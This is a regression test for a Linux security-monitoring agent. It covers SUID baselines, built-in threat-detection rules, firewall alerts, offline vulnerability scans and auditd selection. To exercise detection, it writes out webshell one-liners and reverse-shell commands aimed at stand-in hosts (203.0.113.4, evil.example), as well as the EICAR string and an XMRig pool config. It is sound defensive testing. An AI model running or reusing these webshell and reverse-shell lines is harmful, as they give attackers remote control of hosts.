/** ExSIEM — release regression test. */
/**
 * Two things a fresh Linux agent got wrong, found by running every Linux
 * feature against a real server (tests/linux-agent-features-end-to-end.test.ts):
 *
 * 1. Rootcheck called stock SUID binaries "new". Its SUID audit is a `find`
 *    capped at 30 s, and a walk killed at the cap kept its partial output as if
 *    it were the whole list. On a first scan (a cold disk cache: 41.9 s on the
 *    lane's host) that partial list became the baseline, and the next scan
 *    reported every binary it had missed — /usr/sbin/unix_chkpwd and 13 more —
 *    as a "new SUID/SGID binary since baseline": 13 medium alerts and a high
 *    correlation on a host where nothing had changed. A cut walk on a later
 *    scan was worse: it pruned what it missed, which then came back as "new".
 *    Now a walk that did not finish compares nothing and leaves the baseline
 *    alone, and the scan summary says so.
 *
 * 2. Threat scanning did nothing on a fresh install. It matches files FIM sees
 *    appear or change against hash lists and YARA-subset rules pulled from the
 *    server — and a new tenant has none, so with the switch on, the EICAR test
 *    file dropped in a watched folder raised nothing. The agent now carries four
 *    near-certain rules (EICAR, PHP webshell, reverse shell, XMRig config);
 *    tenant rules load first and replace a built-in by id. The agent's own
 *    files and ExSIEM's documentation must not match them.
 *
 * 3. Switching a firewall ON raised an "Impair Defenses" alert. The firewall
 *    monitor tagged every change with T1562.004 — a re-enable and a single
 *    allow rule removed too, which it logs at info — and the server promotes
 *    any agent event carrying a technique. Now only what weakens the firewall
 *    (switched off, an allow rule added, the ruleset flushed) carries it, and
 *    the server never promotes an info-level firewall event (older agents).
 *
 * 4. An offline manager asked api.osv.dev about every Linux inventory anyway.
 *    EXSIEM_OFFLINE means "never touch the network", and the NVD and MSRC
 *    feeds honour it, but the package scan fell back to api.osv.dev whenever
 *    its local mirror could not answer. Now, offline with no mirror answer,
 *    it asks nothing and reports the scan as not run.
 *
 * Found on GitHub's Ubuntu runner (the agent as a systemd service), not here:
 * 5. Process telemetry chose auditd whenever `auditctl -s` answered — which it
 *    does, with "pid 0", when the tools are installed and no daemon runs — and
 *    then tailed an audit.log nobody writes: no process reported, no warning.
 *    auditd is chosen now only when its daemon runs; otherwise /proc is polled.
 * 6. With ufw installed but inactive (stock Ubuntu) the firewall monitor stopped
 *    at "ufw: off" and never read iptables, the firewall actually in force, so
 *    an inbound allow rule added there went unreported. It reads iptables now,
 *    keeping the ufw profile, and a move between ufw and iptables reports the
 *    profile change without calling every rule of one list added or removed.
 *
 * Run: npx tsx tests/a-fresh-linux-agent-detects-without-false-alarms.test.ts
 */
if (!process.env.DATABASE_URL) process.env.DATABASE_URL = "postgresql://test:test@localhost:5432/test";
if (!process.env.SESSION_SECRET) process.env.SESSION_SECRET = "test-session-secret-at-least-16-chars-long";
import { readdirSync, readFileSync, statSync } from "node:fs";
import { createRequire } from "node:module";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";

const ROOT = join(dirname(fileURLToPath(import.meta.url)), "..");
const require = createRequire(import.meta.url);
const { createRootcheck } = require("../agent/exsiem-rootcheck.js");
const ts = require("../agent/exsiem-threatscan.js");
let passed = 0, failed = 0;
const fails: string[] = [];
function ok(cond: unknown, msg: string) {
  if (cond) { passed++; console.log(`  ✓ ${msg}`); }
  else { failed++; fails.push(msg); console.log(`  ✗ FAIL: ${msg}`); }
}

// ───────────────────────── 1. rootcheck
console.log("\n1. a SUID walk that did not finish is neither a baseline nor compared with one");
{
  const ALL = ["/usr/bin/passwd", "/usr/bin/su", "/usr/bin/sudo", "/usr/sbin/unix_chkpwd", "/usr/bin/mount"];
  let walk: { out: string; complete: boolean } = { out: "", complete: true };
  const files: Record<string, string> = {};
  const rc = createRootcheck({
    platform: "linux", baselinePath: "/state/rc.json", log: () => {},
    exec: () => "", // ps/ss and the rest: nothing
    execWalk: (cmd: string) => /-perm -4000/.test(cmd) ? walk : { out: "", complete: true },
    readFile: (p: string) => { if (p in files) return files[p]; throw Object.assign(new Error("ENOENT"), { code: "ENOENT" }); },
    writeFile: (p: string, d: string) => { files[p] = d; },
    readdir: () => [], readlink: () => "", existsSync: () => false,
    statSync: () => ({ isDirectory: () => true, mode: 0o755 }),
  });
  const suidOf = () => { try { return JSON.parse(files["/state/rc.json"]).suid ?? null; } catch { return null; } };
  const newOnes = (r: any) => r.findings.filter((f: any) => f.check === "suid-new").map((f: any) => f.metadata.path);

  walk = { out: ALL.slice(0, 2).join("\n") + "\n", complete: false };
  let r = rc.scan({ paths: ["/usr"] });
  ok(r.suidCut === true && r.firstRun === false && suidOf() === null, `a first walk cut at its timeout sets no baseline (cut ${r.suidCut}, firstRun ${r.firstRun}, baseline ${JSON.stringify(suidOf())})`);

  walk = { out: ALL.join("\n") + "\n", complete: true };
  r = rc.scan({ paths: ["/usr"] });
  ok(r.firstRun === true && newOnes(r).length === 0 && suidOf()?.length === ALL.length, `the next, complete walk establishes it silently (${suidOf()?.length} files, ${newOnes(r).length} "new")`);

  walk = { out: ALL.slice(0, 1).join("\n") + "\n", complete: false };
  r = rc.scan({ paths: ["/usr"] });
  ok(r.suidCut === true && newOnes(r).length === 0 && suidOf()?.length === ALL.length, `a later cut walk prunes nothing (baseline still ${suidOf()?.length})`);

  walk = { out: [...ALL, "/tmp/.x/rootsh"].join("\n") + "\n", complete: true };
  r = rc.scan({ paths: ["/usr"] });
  ok(JSON.stringify(newOnes(r)) === JSON.stringify(["/tmp/.x/rootsh"]), `…so the next complete walk reports exactly the one new binary (${newOnes(r).join(", ")})`);

  // The default walk, for real: a find on /usr capped at 1 ms is killed, and is
  // classified as cut — not kept as a short list.
  const files2: Record<string, string> = {};
  const real = createRootcheck({
    platform: "linux", baselinePath: "/state/real.json", log: () => {}, findTimeoutMs: 1,
    readFile: (p: string) => { if (p in files2) return files2[p]; throw new Error("ENOENT"); },
    writeFile: (p: string, d: string) => { files2[p] = d; },
  });
  const rr = real.scan({ paths: ["/usr"] });
  ok(rr.suidCut === true && !("/state/real.json" in files2 && JSON.parse(files2["/state/real.json"]).suid), `a real find killed at its cap is cut, and writes no SUID baseline (cut ${rr.suidCut})`);
  const agent = readFileSync(join(ROOT, "agent/exsiem-agent.js"), "utf8");
  ok(/result\.suidCut \? " — the SUID walk did not finish in time/.test(agent) && /suidCut: !!result\.suidCut/.test(agent), "the agent's scan summary says when the SUID walk was cut");
}

// ───────────────────────── 2. built-in threat rules
console.log("\n2. threat scanning has something to match on a fresh install");
{
  for (const r of ts.BUILTIN_THREAT_RULES) { const v = ts.validateYaraRule(r); ok(v.ok, `built-in rule ${r.id} passes the validator the server's rules pass${v.ok ? "" : ` (${v.reason})`}`); }
  const scanner = ts.createThreatScan({ log: () => {}, maxEventsPerCycle: 1e9, readFile: undefined });
  const loaded = scanner.load({ threatYaraRules: ts.withBuiltinRules([]) });
  ok(loaded.ruleCount === ts.BUILTIN_THREAT_RULES.length && loaded.warnings.length === 0, `with no tenant rules, the ${loaded.ruleCount} built-ins load (${loaded.warnings.join("; ") || "no warnings"})`);
  const bytesOf = new Map<string, Buffer>();
  const scanText = (name: string, text: string) => {
    const s = ts.createThreatScan({ log: () => {}, maxEventsPerCycle: 1e9, readFile: (p: string) => bytesOf.get(p)! });
    s.load({ threatYaraRules: ts.withBuiltinRules([]) });
    bytesOf.set(name, Buffer.from(text, "latin1"));
    s.beginCycle();
    return s.scan({ filePath: name, sha256: "", size: Buffer.byteLength(text, "latin1") }).map((e: any) => e.metadata.ruleId);
  };
  const eicar = ["X5O!P%@AP[4\\PZX54(P^)7CC)7}$", "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"].join("");
  const MATCH: Array<[string, string, string]> = [
    ["the EICAR test file", eicar, "builtin-eicar"],
    ["eval(base64_decode($_POST[…]))", `<?php @eval(base64_decode($_POST['c'])); ?>`, "builtin-php-webshell"],
    ["system($_GET[…])", `<?php system($_GET["cmd"]); ?>`, "builtin-php-webshell"],
    ["assert($_REQUEST[…])", `<?php assert($_REQUEST['x']);`, "builtin-php-webshell"],
    ["bash -i >& /dev/tcp/host/port", `#!/bin/sh\nbash -i >& /dev/tcp/203.0.113.4/4444 0>&1\n`, "builtin-reverse-shell"],
    ["sh -i 2>&1 /dev/tcp", `nohup sh -i 2>&1 >/dev/tcp/evil.example/9001 &`, "builtin-reverse-shell"],
    ["an XMRig config.json", `{"autosave":true,"donate-level":1,"pools":[{"url":"pool.minexmr.example:4444","user":"4xyz"}]}`, "builtin-xmrig-config"],
  ];
  for (const [what, text, rule] of MATCH) { const hit = scanText(`/w/${rule}`, text); ok(hit.includes(rule), `${what} → ${rule} (${hit.join(", ") || "nothing"})`); }
  const BENIGN: Array<[string, string]> = [
    ["a form handler that escapes $_POST", `<?php echo htmlspecialchars($_POST['name'] ?? '', ENT_QUOTES); $x = system('uptime'); ?>`],
    ["a TCP health check through /dev/tcp (no interactive shell)", `#!/bin/bash\nif echo > /dev/tcp/127.0.0.1/5432; then echo up; fi\n`],
    ["prose about XMRig's donate-level and stratum+tcp:// URLs", `XMRig reads "donate-level" from its config; pools use stratum+tcp://host:port.`],
    ["the EICAR name without the string", `This folder is for the EICAR-STANDARD-ANTIVIRUS-TEST-FILE check.`],
  ];
  for (const [what, text] of BENIGN) { const hit = scanText("/w/benign", text); ok(hit.length === 0, `${what} → nothing (${hit.join(", ") || "nothing"})`); }

  // The agent's own files and ExSIEM's documentation, as they are.
  const s = ts.createThreatScan({ log: () => {}, maxEventsPerCycle: 1e9 });
  s.load({ threatYaraRules: ts.withBuiltinRules([]) });
  const own: string[] = [];
  for (const d of ["agent", "docs"]) for (const f of readdirSync(join(ROOT, d))) { const p = join(ROOT, d, f); if (statSync(p).isFile()) own.push(p); }
  own.push(join(ROOT, "README.md"), join(ROOT, "agent", "sca-policies", "linux-baseline.json"));
  const ownHits: string[] = [];
  for (const p of own) { s.beginCycle(); for (const e of s.scan({ filePath: p, sha256: "", size: statSync(p).size })) ownHits.push(`${p.replace(ROOT + "/", "")}: ${e.metadata.ruleId}`); }
  ok(own.length > 80 && ownHits.length === 0, `none of the agent's own files, the docs or README matches (${own.length} files: ${ownHits.join("; ") || "no hits"})`);
  const src = readFileSync(join(ROOT, "agent/exsiem-threatscan.js"), "utf8");
  ok(!src.includes("EICAR-STANDARD-ANTIVIRUS") && !/stratum\+tcp/.test(src.slice(src.indexOf("BUILTIN_THREAT_RULES"))), "the rules are written as hex: the agent's file does not carry the EICAR string");

  const custom = { id: "builtin-eicar", name: "Tenant's own EICAR rule", severity: "low", strings: [{ id: "$a", text: "EICAR" }], condition: "any" };
  const merged = ts.withBuiltinRules([custom]);
  ok(merged.filter((r: any) => r.id === "builtin-eicar").length === 1 && merged[0] === custom && merged.length === ts.BUILTIN_THREAT_RULES.length,
    "a tenant rule with a built-in's id replaces it (one rule of that id, the tenant's)");
  const agent = readFileSync(join(ROOT, "agent/exsiem-agent.js"), "utf8");
  ok(/threatYaraRules: withBuiltinRules\(\[\.\.\.\(serverThreatRules\.yaraRules/.test(agent), "the agent loads the built-ins after the server's and local rules");
}

// ───────────────────────── 3. firewall
console.log("\n3. a firewall switched on is not an attack");
{
  const { createFwMon } = require("../agent/exsiem-fwmon.js");
  const events: any[] = [];
  const out: Record<string, string> = { "ufw status": "Status: active\n" };
  const fw = createFwMon({
    platform: "linux", now: () => 1_800_000_000_000, log: () => {}, emit: (e: any) => events.push(e),
    exec: (cmd: string) => { for (const k of Object.keys(out)) if (cmd.includes(k)) return out[k]; return ""; },
    readFileSync: (p: string) => { throw new Error("ENOENT " + p); }, existsSync: () => false,
  });
  fw.start(); fw.poll();
  out["ufw status"] = "Status: inactive\n"; fw.poll();
  out["ufw status"] = "Status: active\n"; fw.poll();
  const off = events.find((e) => e.metadata?.changeType === "disabled");
  const on = events.find((e) => e.metadata?.changeType === "enabled");
  ok(off?.level === "error" && off.metadata.techniqueId === "T1562.004", `switched off: error, T1562.004 (${off?.level}, ${off?.metadata?.techniqueId})`);
  ok(on?.level === "info" && !on.metadata.techniqueId && !on.metadata.mitre && !/T1562/.test(on.message), `switched back on: info, no technique (${on?.level}, ${on?.metadata?.techniqueId ?? "none"}: ${on?.message})`);
  const { classifyAgentDetection } = await import("../server/agentDetectionAlerts");
  const old = { category: "firewall", level: "info", message: "Host firewall re-enabled [T1562.004 …]: iptables", metadata: { changeType: "enabled", techniqueId: "T1562.004", mitre: { techniqueId: "T1562.004" } } };
  ok(classifyAgentDetection(old as any) === null, "an older agent's re-enable, still tagged T1562.004 at info, raises no alert");
  const weak = classifyAgentDetection({ ...off, level: "error" } as any);
  ok(weak?.severity === "high", `a firewall switched off still does (${weak?.severity ?? "none"})`);
}

// ───────────────────────── 4. offline OSV
console.log("\n4. an offline manager does not ask api.osv.dev");
{
  const { scanPackagesDetailed } = await import("../server/vulnScanner");
  const asked: string[] = [];
  const spy = async (url: string) => { asked.push(String(url)); return { ok: true, status: 200, json: async () => ({ results: [] }) } as any; };
  const pkgs = [{ name: "openssl", version: "3.0.2-0ubuntu1.10" }, { name: "bash", version: "5.1-6ubuntu1" }];
  const prior = process.env.EXSIEM_OFFLINE;
  process.env.EXSIEM_OFFLINE = "true";
  const off = await scanPackagesDetailed("Ubuntu:22.04", pkgs as any, spy as any);
  ok(asked.length === 0 && off.complete === false && off.assessed === 0 && off.offline === true,
    `offline, with no mirror answer: nothing sent, the scan is not run and says so (${asked.length} request(s), complete ${off.complete}, assessed ${off.assessed}, offline ${off.offline})`);
  delete process.env.EXSIEM_OFFLINE;
  await scanPackagesDetailed("Ubuntu:22.04", pkgs as any, spy as any);
  ok(asked.some((u) => /api\.osv\.dev\/v1\/querybatch/.test(u)), `online, the same scan asks api.osv.dev (${asked.length} request(s))`);
  if (prior !== undefined) process.env.EXSIEM_OFFLINE = prior;
  const conf = readFileSync(join(ROOT, "docs/CONFIGURATION.md"), "utf8");
  ok(/\| `EXSIEM_OFFLINE` \|[^\n]*OSV/.test(conf), "docs/CONFIGURATION.md's EXSIEM_OFFLINE entry says package scans then use only the local OSV mirror");
}

// ───────────────────────── 5. auditd only when its daemon runs
console.log("\n5. process telemetry uses auditd only when the audit daemon runs");
{
  const { createProcTree } = require("../agent/exsiem-proctree.js");
  const sourceWith = (status: string) => {
    const pt = createProcTree({ platform: "linux", log: () => {}, emit: () => {}, tailIntervalMs: 3_600_000,
      exec: (cmd: string) => (cmd.startsWith("auditctl -s") ? status : ""), readdir: () => [], readFile: () => { throw new Error("ENOENT"); } });
    const src = pt.start(); pt.stop(); return src;
  };
  ok(sourceWith("enabled 1\nfailure 1\npid 0\nrate_limit 0\nbacklog_limit 8192\n") === "proc-poll", `audit tools installed, no daemon ("pid 0") → /proc is polled (${sourceWith("enabled 1\npid 0\n")})`);
  ok(sourceWith("enabled 1\nfailure 1\npid 812\nrate_limit 0\n") === "auditd", `the daemon runs ("pid 812") → auditd (${sourceWith("enabled 1\npid 812\n")})`);
  ok(sourceWith("AUDIT_STATUS: enabled=1 flag=1 pid=0 rate_limit=0") === "proc-poll" && sourceWith("AUDIT_STATUS: enabled=1 flag=1 pid=77 rate_limit=0") === "auditd", "…and the older \"pid=N\" form reads the same way");
  ok(sourceWith("") === "proc-poll", "no auditctl → /proc is polled");
}

// ───────────────────────── 6. ufw inactive: iptables is read
console.log("\n6. with ufw installed but inactive, iptables is the firewall watched");
{
  const { createFwMon } = require("../agent/exsiem-fwmon.js");
  const events: any[] = [];
  const out: Record<string, string> = {
    "ufw status": "Status: inactive\n",
    "iptables-save": "*filter\n:INPUT ACCEPT [0:0]\n-A INPUT -j DOCKER-USER\n-A INPUT -p tcp -m tcp --dport 22 -j ACCEPT\nCOMMIT\n",
  };
  const fw = createFwMon({
    platform: "linux", now: () => 1_800_000_000_000, log: () => {}, emit: (e: any) => events.push(e),
    exec: (cmd: string) => { for (const k of Object.keys(out)) if (cmd.includes(k)) return out[k]; return ""; },
    readFileSync: (p: string) => { throw new Error("ENOENT " + p); }, existsSync: () => false,
  });
  fw.start(); fw.poll();
  out["iptables-save"] = out["iptables-save"].replace("COMMIT", "-A INPUT -s 203.0.113.77/32 -p tcp -m tcp --dport 31337 -j ACCEPT\nCOMMIT");
  fw.poll();
  const added = events.filter((e) => e.metadata?.changeType === "rule-added");
  ok(added.length === 1 && /tcp\/31337/.test(added[0].message) && added[0].metadata.techniqueId === "T1562.004", `an allow rule added with iptables is reported (${added.map((e) => e.message).join(" | ") || "nothing"})`);
  events.length = 0;
  out["ufw status"] = "Status: active\n\nTo                         Action      From\n--                         ------      ----\n22/tcp                     ALLOW       Anywhere\n";
  fw.poll();
  out["ufw status"] = "Status: inactive\n";
  fw.poll();
  const flips = events.map((e) => e.metadata?.changeType);
  ok(flips.includes("enabled") && flips.includes("disabled") && !flips.includes("rule-added") && !flips.includes("rule-removed"),
    `ufw switched on and off: the two profile changes, no rule churn between the two lists (${flips.join(", ")})`);
  ok(events.find((e) => e.metadata?.changeType === "disabled")?.metadata.profile === "ufw", "…and switching ufw off is reported as ufw disabled");
}

console.log("\n7. docs and CI");
{
  const readme = readFileSync(join(ROOT, "agent/README.md"), "utf8").replace(/\s+/g, " ");
  ok(/built-in rules/i.test(readme) && /EICAR/.test(readme) && /webshell/i.test(readme), "agent/README.md says threat scanning carries built-in rules and names them");
  ok(/SUID walk/i.test(readme) && /did not finish/.test(readme), "…and that a SUID walk that did not finish compares nothing");
  ok(/audit \*\*daemon\*\* runs/.test(readme) && /pid` above 0/.test(readme), "…that process telemetry uses auditd only when its daemon runs");
  ok(/installed but inactive \(stock Ubuntu\) the monitor reads iptables/.test(readme), "…and that with ufw inactive the firewall monitor reads iptables");
  const ci = readFileSync(join(ROOT, ".github/workflows/ci.yml"), "utf8");
  ok(ci.includes("tests/a-fresh-linux-agent-detects-without-false-alarms.test.ts"), "this gate runs in CI");
  ok(ci.includes("tests/linux-agent-features-end-to-end.test.ts") || readFileSync(join(ROOT, ".github/workflows/linux-agent-e2e.yml"), "utf8").includes("tests/linux-agent-features-end-to-end.test.ts"), "…and the full Linux lane runs in a workflow");
}

console.log(`\n${failed ? "✗" : "✓"} a-fresh-linux-agent-detects-without-false-alarms: ${passed} passed, ${failed} failed`);
if (failed) { for (const f of fails) console.log(`  - ${f}`); process.exit(1); }
